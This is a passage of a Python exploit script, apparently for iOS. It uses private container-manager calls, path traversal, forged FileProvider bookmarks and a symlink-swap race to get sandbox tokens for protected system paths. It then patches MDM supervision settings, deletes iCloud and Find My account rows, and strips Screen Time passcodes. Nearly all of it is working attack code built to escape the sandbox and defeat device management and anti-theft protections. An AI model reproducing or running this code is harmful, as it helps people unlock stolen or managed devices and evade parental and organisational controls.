           root + "/CloudConfigurationSetAsideDetails.plist"]
    cfs = [x for x in cfs if os.path.exists(x)]
    if not cfs:
        emit("  ✗ CloudConfigurationDetails.plist not found — skip STEP 2")
    for cf in cfs:
        try:
            d = _flow_plist_load(cf)
        except Exception as ex:
            emit("  ✗ load %s: %r" % (os.path.basename(cf), ex))
            continue
        if not isinstance(d, dict):
            emit("  ✗ %s is not a dict" % os.path.basename(cf))
            continue
        emit("")
        emit("  STEP 2/4  PATCH %s" % os.path.basename(cf))
        emit("  " + "─" * 56)
        emit("  Before: IsSupervised=%s  IsMDMUnremovable=%s  Source=%s  Org=%s" % (
            d.get("IsSupervised"), d.get("IsMDMUnremovable"),
            d.get("ConfigurationSource"),
            d.get("OrganizationName") or d.get("OrganizationMagic") or "Skip this step"))
        if (d.get("IsSupervised") is False and d.get("IsMDMUnremovable") is False
                and d.get("ConfigurationSource") == 0):
            emit("  ✓ Already disabled — skip this step")
            continue
        if APPLY:
            bak = os.path.join(root, ".hotd0g_cf_bak_" + ts + "_" + os.path.basename(cf))
            shutil.copy2(cf, bak)
            emit("  ✓ backup: " + os.path.basename(bak))
        for k, v in (("IsSupervised", False), ("IsMDMUnremovable", False),
                     ("ConfigurationSource", 0), ("CloudConfigurationUIComplete", True),
                     ("ConfigurationWasApplied", True), ("AllowPairing", True),
                     ("PostSetupProfileWasInstalled", True), ("IsMandatory", False)):
            d[k] = v
        drop = ("ConfigurationURL", "MDMServerUID", "OrganizationMagic",
                "SupervisorHostCertificates")
        for k in list(d.keys()):
            if k in drop or k.startswith("Organization"):
                del d[k]
        if APPLY:
            try:
                _flow_plist_save(cf, d)
            except Exception as ex:
                emit("  ✗ save %s: %r" % (os.path.basename(cf), ex))
                continue
        emit("  After:  IsSupervised=%s  IsMDMUnremovable=%s  Source=%s  Org=%s" % (
            d.get("IsSupervised"), d.get("IsMDMUnremovable"), d.get("ConfigurationSource"),
            "cleared"))
        if APPLY:
            emit("  ✓ Supervision & restrictions cleared")
        else:
            emit("  ○ DRY-RUN — chưa ghi file; thêm --apply để thực thi")

    emit("")
    emit("  STEP 3/4  REMOVE MDM LEFTOVERS")
    emit("  " + "─" * 56)
    qdir = root + "/.hotd0g_mdm_quarantine_" + ts
    keep = set(os.path.basename(x) for x in cfs)
    moved = 0
    if APPLY:
        os.makedirs(qdir, exist_ok=True)
    for nm in sorted(os.listdir(root)):
        if nm in keep or nm.startswith(".hotd0g"):
            continue
        if APPLY:
            try:
                os.rename(root + "/" + nm, qdir + "/" + nm)
                emit("  ✓ quarantined: " + nm)
                moved += 1
            except Exception as ex:
                emit("  ✗ quarantine %s: %r" % (nm, ex))
        else:
            emit("  ○ would quarantine: " + nm)
            moved += 1
    if APPLY:
        emit("  ✓ %d entries quarantined (reversible) → %s" % (
            moved, os.path.basename(qdir)))
    else:
        emit("  ○ DRY-RUN — sẽ quarantine %d entries (chưa làm)" % moved)
    emit("")
    emit("  STEP 4/4  NEXT: Accounts & Screen Time")
    emit("  " + "─" * 56)
    emit("  → chạy --acc-flow (Accounts) và --st-flow (Preferences).")
    if APPLY:
        emit("  ✓ MDM flow done — CHƯA tắt máy.")
        _show_progress(_mark_flow("mdm"))
    else:
        emit("  ✓ MDM DRY-RUN done — chưa ghi gì, chưa đổi state.")


def _account_backup(db, ts):
    import shutil
    bdir = os.path.join(os.path.dirname(db), ".hotd0g_acc_bak_" + ts)
    os.makedirs(bdir, exist_ok=True)
    for suffix in ("", "-wal", "-shm"):
        p = db + suffix
        if os.path.exists(p):
            shutil.copy2(p, bdir + "/" + os.path.basename(p))
    return bdir


def accounts_flow(accdir):
    """STEP 4/4: scan Accounts sqlite for iCloud/FindMy account rows and delete them."""
    import sqlite3, time
    ts = time.strftime("%Y%m%d-%H%M%S")
    emit("")
    emit("  STEP 4/4  iCLOUD + FIND MY (ACCOUNTS)")
    emit("  " + "─" * 56)
    emit("  mode: " + ("APPLY — xoá thật" if APPLY else "DRY-RUN — chỉ quét, chưa xoá"))
    dbs = []
    if os.path.isdir(accdir):
        for dp, dn, fn in os.walk(accdir):
            dn[:] = [d for d in dn if not d.startswith(".hotd0g")]
            for f in fn:
                if f.endswith(".sqlite") and f.lower().startswith("accounts"):
                    dbs.append(os.path.join(dp, f))
    elif os.path.isfile(accdir):
        dbs = [accdir]
    if not dbs:
        emit("  Accounts: no Accounts3.sqlite → skip")
        if APPLY:
            _show_progress(_mark_flow("acc"))
        else:
            emit("  ○ DRY-RUN — chưa ghi state")
        return
    for db in dbs:
        try:
            if APPLY:
                _account_backup(db, ts)
            con = sqlite3.connect(db)
            cur = con.cursor()
            tbls = [r[0] for r in cur.execute(
                "select name from sqlite_master where type='table'")]
            if "ZACCOUNT" not in tbls:
                emit("  skip (no ZACCOUNT): " + os.path.relpath(db, accdir))
                con.close()
                continue
            rows = cur.execute(
                "select a.Z_PK, a.ZUSERNAME, a.ZIDENTIFIER, t.ZIDENTIFIER, t.ZACCOUNTTYPEDESCRIPTION "
                "from ZACCOUNT a left join ZACCOUNTTYPE t on a.ZACCOUNTTYPE=t.Z_PK").fetchall()
            cand = []
            for r in rows:
                desc = (r[4] or "").lower()
                tid = (str(r[3]) if r[3] is not None else "").lower()
                if ("icloud" in desc or "icloud" in str(r[1] or "").lower()
                        or "appleaccount" in tid or "cloudkit" in tid
                        or "devicelocator" in tid or "findmy" in tid):
                    cand.append(r)
            emit("  db: %s" % os.path.relpath(db, accdir))
            emit("  accounts=%d  iCloud/FindMy candidates=%d" % (len(rows), len(cand)))
            for r in cand[:20]:
                emit("    - pk=%s user=%s type=%s" % (r[0], r[1], r[4] or r[3]))
            if not cand:
                emit("  ✓ no iCloud — skip")
                con.close()
                continue
            if not APPLY:
                emit("  ○ DRY-RUN — sẽ xoá %d iCloud/FindMy account rows (chưa xoá)" % len(cand))
                con.close()
                continue
            pks = set(int(r[0]) for r in cand)
            # children with ZPARENTACCOUNT
            for _ in range(3):
                try:
                    q = "select Z_PK from ZACCOUNT where ZPARENTACCOUNT in (%s)" % (
                        ",".join(str(x) for x in pks))
                    more = set(int(r[0]) for r in cur.execute(q))
                    pks |= more
                except Exception:
                    break
            pk_s = ",".join(str(x) for x in sorted(pks))
            n0 = len(pks)
            for t in ("ZACCOUNTPROPERTY", "Z_2ENABLEDDATACLASSES", "Z_2PROVISIONEDDATACLASSES"):
                if t not in tbls:
                    continue
                cols = [r[1] for r in cur.execute('pragma table_info("%s")' % t)]
                ac = [c for c in cols if "ACCOUNT" in c.upper() or c == "ZOWNER"]
                for c in ac:
                    try:
                        cur.execute('delete from "%s" where "%s" in (%s)' % (t, c, pk_s))
                    except Exception:
                        pass
            cur.execute("delete from ZACCOUNT where Z_PK in (%s)" % pk_s)
            con.commit()
            try:
                cur.execute("PRAGMA wal_checkpoint(TRUNCATE)")
            except Exception:
                pass
            con.close()
            emit("  ✓ deleted %d iCloud/FindMy account rows from %s" % (
                n0, os.path.basename(db)))
        except Exception as ex:
            emit("  ✗ accounts flow: %r" % (ex,))
    if APPLY:
        emit("  ✓ iCloud & FindMy hidden")
        emit("  ! FMI Library skipped (systemgroup protected)")
        _show_progress(_mark_flow("acc"))
    else:
        emit("  ○ DRY-RUN — chưa xoá gì, chưa đổi state")


def screentime_flow(target):
    """Search ScreenTimeAgent plist in Preferences; disable + clear passcode."""
    import time, shutil
    ts = time.strftime("%Y%m%d-%H%M%S")
    emit("")
    emit("  STEP 4/4  SCREEN TIME")
    emit("  " + "─" * 56)
    emit("  mode: " + ("APPLY — ghi thật" if APPLY else "DRY-RUN — chỉ đọc, chưa ghi"))
    cands = []
    total = 0
    if os.path.isdir(target):
        for dp, dn, fn in os.walk(target):
            dn[:] = [d for d in dn if not d.startswith(".hotd0g")]
            for nm in fn:
                total += 1
                if "screentime" in nm.lower() and nm.lower().endswith(".plist"):
                    cands.append(os.path.join(dp, nm))
    elif os.path.isfile(target):
        cands = [target]
    if not cands:
        emit("  ScreenTimeAgent.plist: not found → skip (đã quét %d files)" % total)
        if APPLY:
            _show_progress(_mark_flow("st"))
        else:
            emit("  ○ DRY-RUN — chưa ghi state")
        return
    for p in cands:
        try:
            d = _flow_plist_load(p)
            if not isinstance(d, dict):
                emit("  ✗ %s is not a dict" % os.path.basename(p)); continue
            emit("  file: " + os.path.basename(p))
            emit("  before: ScreenTimeEnabled=%s  SyncEnabled=%s" % (
                d.get("ScreenTimeEnabled"), d.get("SyncEnabled")))
            if APPLY:
                bak = p + ".hotd0g_bak_" + ts
                shutil.copy2(p, bak)
            d["ScreenTimeEnabled"] = False
            d["SyncEnabled"] = False
            passkeys = [k for k in list(d.keys())
                        if ("passcode" in k.lower() or "password" in k.lower())]
            for k in passkeys:
                del d[k]
            if APPLY:
                _flow_plist_save(p, d)
            emit("  after:  ScreenTimeEnabled=%s  SyncEnabled=%s" % (
                d.get("ScreenTimeEnabled"), d.get("SyncEnabled")))
            if APPLY:
                emit("  ✓ passcode keys removed: %d" % len(passkeys))
                emit("  ✓ Screen Time disabled")
            else:
                emit("  ○ would remove passcode keys: %d" % len(passkeys))
                emit("  ○ would disable Screen Time")
        except Exception as ex:
            emit("  ✗ screentime flow: %r" % (ex,))
    if APPLY:
        emit("  ✓ Screen Time done — CHƯA tắt máy.")
        _show_progress(_mark_flow("st"))
    else:
        emit("  ○ DRY-RUN — chưa ghi gì, chưa đổi state")


if "--skip-mdm" in sys.argv[1:] and APPLY:
    _mark_flow("mdm")


# ================= --c13: no-AppGroup class-13 path traversal =================
if C13_TARGET:
    try:
        CM = ctypes.CDLL("/usr/lib/system/libsystem_containermanager.dylib")
    except OSError as ex:
        sys.exit("[!] containermanager: %r" % (ex,))
    CM.container_query_create.restype = c_void
    CM.container_query_create.argtypes = []
    CM.container_query_free.argtypes = [c_void]
    CM.container_query_set_class.argtypes = [c_void, ctypes.c_uint64]
    CM.container_query_set_group_identifiers.argtypes = [c_void, c_void]
    CM.container_query_operation_set_part.argtypes = [c_void, ctypes.c_uint64]
    CM.container_query_operation_set_flags.argtypes = [c_void, ctypes.c_uint64]
    CM.container_query_get_single_result.restype = c_void
    CM.container_query_get_single_result.argtypes = [c_void]
    CM.container_object_get_path.restype = ctypes.c_char_p
    CM.container_object_get_path.argtypes = [c_void]
    CM.container_copy_sandbox_token.restype = c_void
    CM.container_copy_sandbox_token.argtypes = [c_void]
    CM.container_query_operation_set_part_domain.argtypes = [c_void, ctypes.c_char_p]
    CM.container_query_operation_set_part_domain.restype = None
    libc = ctypes.CDLL("/usr/lib/libSystem.B.dylib")
    libc.free.argtypes = [c_void]

    q = CM.container_query_create()
    arr = libxpc.xpc_array_create(None, 0)
    libxpc.xpc_array_append_value(arr, libxpc.xpc_string_create(b"systemgroup.com.apple.mobilegestaltcache"))
    CM.container_query_set_class(q, 13)
    CM.container_query_set_group_identifiers(q, arr)
    CM.container_query_operation_set_part(q, 3)
    trav = "../../../../../../../../" + C13_TARGET
    CM.container_query_operation_set_part_domain(q, trav.encode("utf-8"))
    CM.container_query_operation_set_flags(q, 0x8000000000)
    res = CM.container_query_get_single_result(q)
    log("[*] c13 result:", bool(res))
    tok = None
    if res:
        pp = CM.container_object_get_path(res)
        if pp:
            log("[*] c13 path:", pp.decode("utf-8", "replace"))
        tp = CM.container_copy_sandbox_token(res)
        if tp:
            tok = ctypes.string_at(tp).decode("utf-8", "replace")
            libc.free(tp)
    if not tok:
        sys.exit("[-] c13: no token (patched on this iOS, or path not accessible)")
    h = _consume(tok.encode()) if _consume else -1
    log("[*] c13 consume handle:", h)
    if RW:
        rw_report(C13_TARGET)
    elif "--dump" in sys.argv[1:]:
        show_target(C13_TARGET, dump=True)
    else:
        show_target(C13_TARGET)
    sys.exit(0)

# ================= optional route: SystemGroup MobileGestalt (splork) =================
if "--adv" in sys.argv[1:]:
    MG_CACHES = ADV_TARGET or "/private/var/containers/Shared/SystemGroup/systemgroup.com.apple.mobilegestaltcache/Library/Caches"
    try:
        CM = ctypes.CDLL("/usr/lib/system/libsystem_containermanager.dylib")
    except OSError as ex:
        sys.exit("[!] containermanager: %r" % (ex,))
    CM.container_query_create.restype = c_void
    CM.container_query_create.argtypes = []
    CM.container_query_free.argtypes = [c_void]
    CM.container_query_set_class.argtypes = [c_void, ctypes.c_uint64]
    CM.container_query_set_group_identifiers.argtypes = [c_void, c_void]
    CM.container_query_operation_set_part.argtypes = [c_void, ctypes.c_uint64]
    CM.container_query_operation_set_flags.argtypes = [c_void, ctypes.c_uint64]
    CM.container_query_get_single_result.restype = c_void
    CM.container_query_get_single_result.argtypes = [c_void]
    CM.container_object_get_path.restype = ctypes.c_char_p
    CM.container_object_get_path.argtypes = [c_void]
    CM.container_copy_sandbox_token.restype = c_void
    CM.container_copy_sandbox_token.argtypes = [c_void]
    libc = ctypes.CDLL("/usr/lib/libSystem.B.dylib")
    libc.free.argtypes = [c_void]

    def _group_array(g):
        arr = libxpc.xpc_array_create(None, 0)
        st = libxpc.xpc_string_create(g.encode())
        libxpc.xpc_array_append_value(arr, st)
        return arr

    def _query(g, part, flags):
        q = CM.container_query_create()
        if not q:
            return None, None
        CM.container_query_set_class(q, 7)
        CM.container_query_set_group_identifiers(q, _group_array(g))
        CM.container_query_operation_set_part(q, part)
        CM.container_query_operation_set_flags(q, flags)
        res = CM.container_query_get_single_result(q)
        path = None
        if res:
            pp = CM.container_object_get_path(res)
            if pp:
                path = pp.decode("utf-8", "replace")
        tok = None
        if res:
            tp = CM.container_copy_sandbox_token(res)
            if tp:
                tok = ctypes.string_at(tp).decode("utf-8", "replace")
                libc.free(tp)
        CM.container_query_free(q)
        return path, tok

    groups = chosen_groups()
    log("[*] bundle=%s  app groups=%s" % (current_bundle_id(), groups))
    chosen = None
    for g in groups:
        path, _ = _query(g, 0, 0x900000001)
        log("[*] app group", g, "container:", path)
        if path:
            chosen = (g, path)
            break
    if not chosen:
        sys.exit("[-] no App Group container found (app has no com.apple.security.application-groups entitlement?)")
    g, container = chosen
    caches = container + "/Library/Caches"
    backup = caches + ".hotd0g_bak"
    token = None
    try:
        try:
            os.makedirs(container + "/Library", exist_ok=True)
        except Exception as ex:
            log("[!] mkdir Library:", repr(ex))
        if os.path.islink(caches):
            os.unlink(caches)
        if not os.path.exists(caches):
            os.makedirs(caches)
        if os.path.exists(backup):
            log("[!] backup already exists:", backup)
        else:
            os.rename(caches, backup)
            os.symlink(MG_CACHES, caches)
            log("[*] Caches symlink installed ->", MG_CACHES)
            for flags in (0x8100000000, 0x0900000000, 0x0800000000):
                path, tok = _query(g, 3, flags)
                log("[*] query flags=0x%x path=%s token=%s" % (
                    flags, path, "yes" if tok else "no"))
                if tok:
                    log("[*] token path:", next((p for p in tok.split(";") if p.startswith("/")), "?"))
                    log("[*] token preview:", tok[:200])
                    token = tok
                    break
    finally:
        try:
            if os.path.islink(caches):
                os.unlink(caches)
            if os.path.exists(backup) and not os.path.exists(caches):
                os.rename(backup, caches)
                log("[*] restored original Caches")
        except Exception as ex:
            log("[!] restore error:", repr(ex))
    if not token:
        sys.exit("[-] no token from container_query")
    h = _consume(token.encode()) if _consume else -1
    log("[*] advance consume handle:", h)
    log("[*] MG caches exists=%s readable=%s writable=%s" % (
        os.path.exists(MG_CACHES), os.access(MG_CACHES, os.R_OK),
        os.access(MG_CACHES, os.W_OK)))
    try:
        show_target(MG_CACHES, dump=("--dump" in sys.argv[1:]))
    except Exception as ex:
        log("[-] show_target:", repr(ex))
    sys.exit(0)

# ================= phase 1: control getVoiceShortcutsWithCompletion: =================
log("\n===== STAGE 1: control getVoiceShortcutsWithCompletion: =====")
args = rpc("getVoiceShortcutsWithCompletion:", "v24@0:8@?16", [None],
           'v24@?0@"NSArray"8@"NSError"16')
if args:
    arr = args[1] if len(args) > 1 else 0
    er = args[2] if len(args) > 2 else 0
    log("[+] control reply args:", len(args), "count=",
        msg(arr, "count", ctypes.c_ulong) if arr else None, "error=", err_text(er))
else:
    log("[-] control: no decoded reply")
    sys.exit(0)

# ================= phase 2: hd_grant -> Mobile Documents =================
base = "/private/var/mobile/Library/Mobile Documents"
log("\n===== STAGE 2: hd_grant(Mobile Documents) =====")
log("before: exists=%s readable=%s listable=%s" % (
    os.path.exists(base), os.access(base, os.R_OK), os.access(base, os.X_OK)))

bm_base = bookmark_for(base)
if bm_base:
    st = do_resolve(bm_base)
    if st:
        w = st.get("wrapper", 0)
        if w:
            sc, resolved = wrapper_scope(w)
            log("[*] wrapper url:", resolved, " scope len:",
                msg(sc, "length", ctypes.c_ulong) if sc else 0)
            consume(sc)
        else:
            log("[-] wrapper nil; error:", err_text(st.get("error", 0)))
        log("after: readable=%s listable=%s" % (os.access(base, os.R_OK), os.access(base, os.X_OK)))
        try:
            log("listdir head:", os.listdir(base)[:8])
        except Exception as ex:
            log("listdir:", repr(ex))
else:
    log("[-] no bookmark for base path")

# ================= phase 3: carrier bookmark -> fp identifier =================
carrier_path = base + "/com~apple~CloudDocs"
log("\n===== STAGE 3: carrier bookmark =====")
log("carrier exists:", os.path.exists(carrier_path))
carrier = bookmark_for(carrier_path)
if not carrier:
    sys.exit("[-] no carrier bookmark (iCloud Drive off? path missing?)")
cbytes = nsdata_bytes(carrier)
log("[*] carrier bookmark:", len(cbytes), "bytes")
rec = bm_record(cbytes, 0x2070)
if not rec:
    sys.exit("[-] bookmark has no record 0x2070 (FileProvider id)")
ty, fp = rec
fpid = fp.decode("utf-8", "replace")
log("[*] 0x2070 type=0x%x fpid=%s" % (ty, fpid))
parts = fpid.split("/")
if len(parts) < 4:
    sys.exit("[-] unexpected fpid")
blob = parts[1]
domain = parts[3]
log("[*] blob length:", len(blob), " domain:", domain)

# ================= phase 4: forge bookmark for the target =================
if RACE:
    TARGET = "/private/var/mobile/Containers/Shared/AppGroup"
else:
    TARGET = sys.argv[1] if len(sys.argv) > 1 else "/private/var/mobile/Containers/Data/Application"
MEDIA = "/private/var/mobile/Media"
CONT = "/private/var/mobile/Containers"
LIB = "/private/var/mobile/Library"
log("\n===== STAGE 4: forge target =====")
log("target:", TARGET)

if TARGET == MEDIA or TARGET.startswith(MEDIA + "/"):
    route = "photos"
    item = "../../../../../Media" + TARGET[len(MEDIA):]
    newfpid = "fp:/%s/com.apple.mobileslideshow.PhotosFileProvider//%s" % (blob, item)
elif TARGET.startswith(CONT + "/"):
    route = "photos"
    item = "../../../../" + TARGET[len(CONT) + 1:]
    newfpid = "fp:/%s/com.apple.mobileslideshow.PhotosFileProvider//%s" % (blob, item)
elif TARGET == LIB or TARGET.startswith(LIB + "/"):
    route = "localstorage-fid"
    try:
        ino = os.stat(TARGET).st_ino
    except OSError as ex:
        sys.exit("[-] cannot stat target for inode: %r" % (ex,))
    log("[*] LocalStorage fid route, inode:", ino)
    newfpid = "fp:/%s/com.apple.FileProvider.LocalStorage//fid=%d" % (blob, ino)
else:
    sys.exit("[-] target must be under /private/var/mobile/{Media,Containers,Library}")

log("[*] route:", route)
log("[*] forged fpid:", newfpid[:200])
forged = bm_rebuild(cbytes, 0x2070, newfpid.encode("utf-8"), 0x0101)
log("[*] forged bookmark:", len(forged), "bytes")
fbm = nsdata_from_bytes(forged)

st2 = do_resolve(fbm)
if not st2:
    sys.exit("[-] no reply")
w2 = st2.get("wrapper", 0)
if not w2:
    log("[-] forged resolve: wrapper nil; error:", err_text(st2.get("error", 0)))
    sys.exit(0)

sc2, resolved2 = wrapper_scope(w2)
log("[*] resolved url:", resolved2)
log("[*] scope len:", msg(sc2, "length", ctypes.c_ulong) if sc2 else 0)
h2 = consume(sc2)
log("[*] after consume: exists=%s readable=%s writable=%s listable=%s" % (
    os.path.exists(TARGET), os.access(TARGET, os.R_OK),
    os.access(TARGET, os.W_OK), os.access(TARGET, os.X_OK)))
try:
    entries = os.listdir(TARGET)
    log("[+] LISTED", len(entries), "entries:", entries[:10])
    for e in entries[:3]:
        log("   ", e)
except Exception as ex:
    log("[-] listdir failed:", repr(ex))
log("[*] done")

if RW and not RACE:
    rw_report(TARGET, protect=("Accounts" in TARGET))

if ACC_FLOW and not RACE:
    accounts_flow(TARGET)

if ST_FLOW and not RACE:
    screentime_flow(TARGET)

if "--dump" in sys.argv[1:] and not RACE:
    try:
        show_target(TARGET, dump=True)
    except Exception as ex:
        log("[-] show_target:", repr(ex))

# ================= --race: SystemGroup MobileGestalt via App Group swap (27.3+) =================
if RACE:
    import time
    import random
    import stat
    AP = "/private/var/mobile/Containers/Shared/AppGroup"
    MGC = "/private/var/containers/Shared/SystemGroup/systemgroup.com.apple.mobilegestaltcache"
    MGG = MGC + "/Library/Caches"
    RACE_LINK = MGC
    if RACE_TARGET:
        STAGE = AP + "/.hotd0g_stage_%d" % os.getpid()
        try:
            os.makedirs(STAGE + "/Library", exist_ok=True)
            _sc = STAGE + "/Library/Caches"
            if os.path.islink(_sc):
                os.unlink(_sc)
            if not os.path.lexists(_sc):
                os.symlink(RACE_TARGET, _sc)
            RACE_LINK = STAGE
            log("[*] race stage:", STAGE, "Library/Caches ->", RACE_TARGET)
        except OSError as ex:
            log("[!] race stage:", repr(ex))
    log("\n===== RACE: SystemGroup MobileGestalt via App Group container swap =====")

    try:
        CM = ctypes.CDLL("/usr/lib/system/libsystem_containermanager.dylib")
    except OSError as ex:
        sys.exit("[!] containermanager: %r" % (ex,))
    CM.container_query_create.restype = c_void
    CM.container_query_create.argtypes = []
    CM.container_query_free.argtypes = [c_void]
    CM.container_query_set_class.argtypes = [c_void, ctypes.c_uint64]
    CM.container_query_set_group_identifiers.argtypes = [c_void, c_void]
    CM.container_query_operation_set_part.argtypes = [c_void, ctypes.c_uint64]
    CM.container_query_operation_set_flags.argtypes = [c_void, ctypes.c_uint64]
    CM.container_query_get_single_result.restype = c_void
    CM.container_query_get_single_result.argtypes = [c_void]
    CM.container_object_get_path.restype = ctypes.c_char_p
    CM.container_object_get_path.argtypes = [c_void]
    CM.container_copy_sandbox_token.restype = c_void
    CM.container_copy_sandbox_token.argtypes = [c_void]
    libc = ctypes.CDLL("/usr/lib/libSystem.B.dylib")
    libc.free.argtypes = [c_void]

    def _garr(g):
        arr = libxpc.xpc_array_create(None, 0)
        st = libxpc.xpc_string_create(g.encode())
        libxpc.xpc_array_append_value(arr, st)
        return arr

    def _q(g, part, flags):
        q = CM.container_query_create()
        if not q:
            return None, None
        CM.container_query_set_class(q, 7)
        CM.container_query_set_group_identifiers(q, _garr(g))
        CM.container_query_operation_set_part(q, part)
        CM.container_query_operation_set_flags(q, flags)
        res = CM.container_query_get_single_result(q)
        path = None
        if res:
            pp = CM.container_object_get_path(res)
            if pp:
                path = pp.decode("utf-8", "replace")
        tok = None
        if res:
            tp = CM.container_copy_sandbox_token(res)
            if tp:
                tok = ctypes.string_at(tp).decode("utf-8", "replace")
                libc.free(tp)
        CM.container_query_free(q)
        return path, tok

    groups_here = chosen_groups()
    log("[*] bundle=%s  app groups=%s" % (current_bundle_id(), groups_here))
    if not groups_here:
        sys.exit("[-] no com.apple.security.application-groups entitlement for this app; class-7 AppGroup route needs one")
    candidates = []
    for g0 in groups_here:
        p0, _ = _q(g0, 0, 0x900000001)
        log("[*] race group", g0, "container:", p0)
        if p0:
            candidates.append((g0, p0))
    if not candidates:
        sys.exit("[-] no App Group container found")
    grp, container = candidates[0]
    if CLEAN:
        cleanup_duplicates(AP, grp, container)
        try:
            p9, _ = _q(grp, 0, 0x900000001)
            emit("after cleanup container:", p9)
        except Exception as ex:
            emit("after cleanup query FAIL:", repr(ex))
        sys.exit(0)
    def race_one(grp, container):
        backup = AP + "/.hotd0g_swap_backup_" + os.path.basename(container)
        try:
            p3, tok3 = _q(grp, 3, 0xA300000000)
            log("[*] qtest part3 flags=0xA300000000 (no swap): path=%s token=%s" % (
                p3, "yes" if tok3 else "no"))
        except Exception as ex:
            log("[!] qtest:", repr(ex))
        try:
            import plistlib
            names = []
            for nm in os.listdir(AP):
                meta = AP + "/" + nm + "/.com.apple.mobile_container_manager.metadata.plist"
                if os.path.exists(meta):
                    try:
                        with open(meta, "rb") as fh:
                            md = plistlib.load(fh)
                        if md.get("MCMMetadataIdentifier") == grp:
                            names.append(nm)
                    except Exception:
                        pass
            log("[*] containers with group id:", names)
        except Exception as ex:
            log("[!] container scan:", repr(ex))

        # recover leftovers from an interrupted attempt
        try:
            if os.path.islink(container):
                os.unlink(container)
            if os.path.exists(backup) and not os.path.exists(container):
                os.rename(backup, container)
                log("[*] recovered stale swap backup")
        except OSError as ex:
            log("[!] stale backup recovery:", repr(ex))

        tst = AP + "/.hotd0g_perm_%d" % os.getpid()
        try:
            if os.path.lexists(tst):
                os.unlink(tst)
            os.symlink("/private/tmp", tst)
            os.unlink(tst)
            pw = True
        except OSError as ex:
            pw = False
            log("[!] parentWrite:", repr(ex))
        log("[*] parentWrite symlink:", pw)
        if not pw:
            sys.exit("[-] no write in AppGroup parent (hotd0g grant failed?)")

        token = None
        try:
            for attempt in range(120):
                try:
                    np, _ = _q(grp, 0, 0x900000001)
                except Exception as ex:
                    np = None
                    log("[!] refresh container:", repr(ex))
                if not np:
                    log("[!] refresh: no container path; stopping")
                    break
                if np != container:
                    log("[*] container drifted:", container, "->", np)
                    container = np
                    backup = AP + "/.hotd0g_swap_backup_" + os.path.basename(container)

                if os.path.islink(container):
                    os.unlink(container)
                if os.path.exists(backup) and not os.path.exists(container):
                    os.rename(backup, container)
                try:
                    st = os.lstat(container)
                    if not stat.S_ISDIR(st.st_mode):
                        log("[!] container is not a dir; stopping")
                        break
                except OSError as ex:
                    log("[!] lstat container:", repr(ex))
                    break

                try:
                    libdir = container + "/Library"
                    os.makedirs(libdir, exist_ok=True)
                    caches = libdir + "/Caches"
                    if os.path.islink(caches):
                        os.unlink(caches)
                    if not os.path.exists(caches):
                        os.mkdir(caches)
                    elif not os.path.isdir(caches):
                        os.unlink(caches)
                        os.mkdir(caches)
                except OSError as ex:
                    log("[!] ensure real Caches:", repr(ex))
                    break

                delay = attempt * 2 + random.randint(0, 1)
                sym = AP + "/.hotd0g_sw_%d_%d" % (os.getpid(), attempt)
                if os.path.lexists(sym):
                    os.unlink(sym)
                try:
                    os.symlink(RACE_LINK, sym)
                except OSError as ex:
                    log("[!] symlink:", repr(ex))
                    break

                ready = threading.Event()
                out = {}

                def worker():
                    q = CM.container_query_create()
                    if not q:
                        ready.set()
                        return
                    CM.container_query_set_class(q, 7)
                    CM.container_query_set_group_identifiers(q, _garr(grp))
                    CM.container_query_operation_set_part(q, 3)
                    CM.container_query_operation_set_flags(q, 0xA300000000)
                    ready.set()
                    out["t_start"] = time.perf_counter()
                    res = CM.container_query_get_single_result(q)
                    out["t_end"] = time.perf_counter()
                    out["res"] = bool(res)
                    if res:
                        pp = CM.container_object_get_path(res)
                        if pp:
                            out["path"] = pp.decode("utf-8", "replace")
                        tp = CM.container_copy_sandbox_token(res)
                        if tp:
                            out["token"] = ctypes.string_at(tp).decode("utf-8", "replace")
                            libc.free(tp)
                    CM.container_query_free(q)

                th = threading.Thread(target=worker)
                th.start()
                ready.wait(5)
                t0 = time.perf_counter()
                while (time.perf_counter() - t0) * 1000000.0 < delay:
                    pass
                moved = False
                linked = False
                try:
                    os.rename(container, backup)
                    moved = True
                    os.rename(sym, container)
                    linked = True
                    t_swap = time.perf_counter()
                except OSError as ex:
                    t_swap = time.perf_counter()
                    log("[!] swap:", repr(ex))
                th.join(10)
                try:
                    if linked and os.path.islink(container):
                        os.unlink(container)
                    if os.path.lexists(sym):
                        os.unlink(sym)
                    if moved and os.path.exists(backup) and not os.path.exists(container):
                        os.rename(backup, container)
                except OSError as ex:
                    log("[!] cleanup:", repr(ex))

                tok = out.get("token")
                path = out.get("path")
                ts = out.get("t_start")
                te = out.get("t_end")
                dt_swap = ((t_swap - ts) * 1e6) if ts else -1
                dur = ((te - ts) * 1e6) if (ts and te) else -1
                log("attempt %d delay=%d res=%s path=%s token=%s dt_swap=%.0f dur=%.0f" % (
                    attempt, delay, out.get("res"), path, "yes" if tok else "no",
                    dt_swap, dur))
                _want = RACE_TARGET if RACE_TARGET else "systemgroup.com.apple.mobilegestaltcache"
                if tok and _want in tok:
                    token = tok
                    log("[*] RACE WIN token path:",
                        next((p for p in tok.split(";") if p.startswith("/")), "?"))
                    log("[*] token preview:", tok[:200])
                    break
        finally:
            try:
                if os.path.islink(container):
                    os.unlink(container)
                if os.path.exists(backup) and not os.path.exists(container):
                    os.rename(backup, container)
                    log("[*] restored original container")
            except OSError as ex:
                log("[!] final restore:", repr(ex))

        return token

    token = None
    for grp, container in candidates:
        log("[*] ===== race try group: %s =====" % grp)
        token = race_one(grp, container)
        if token:
            break
        log("[-] group", grp, "race failed; trying next group")

    if not token:
        sys.exit("[-] race: no MobileGestalt token")
    h = _consume(token.encode()) if _consume else -1
    log("[*] race consume handle:", h)
    if RACE_TARGET:
        if MDM_FLOW:
            mdm_flow(RACE_TARGET)
        elif RW:
            rw_report(RACE_TARGET)
        else:
            show_target(RACE_TARGET, dump=("--dump" in sys.argv[1:]))
        sys.exit(0)
    log("[*] MG caches exists=%s readable=%s writable=%s" % (
        os.path.exists(MGG), os.access(MGG, os.R_OK), os.access(MGG, os.W_OK)))
    try:
        log("[+] MG caches listdir:", os.listdir(MGG)[:10])
        pl = MGG + "/com.apple.MobileGestalt.plist"
        log("[*] plist exists:", os.path.exists(pl),
            "size:", os.path.getsize(pl) if os.path.exists(pl) else -1)
    except Exception as ex:
        log("[-] MG listdir:", repr(ex))
    sys.exit(0)
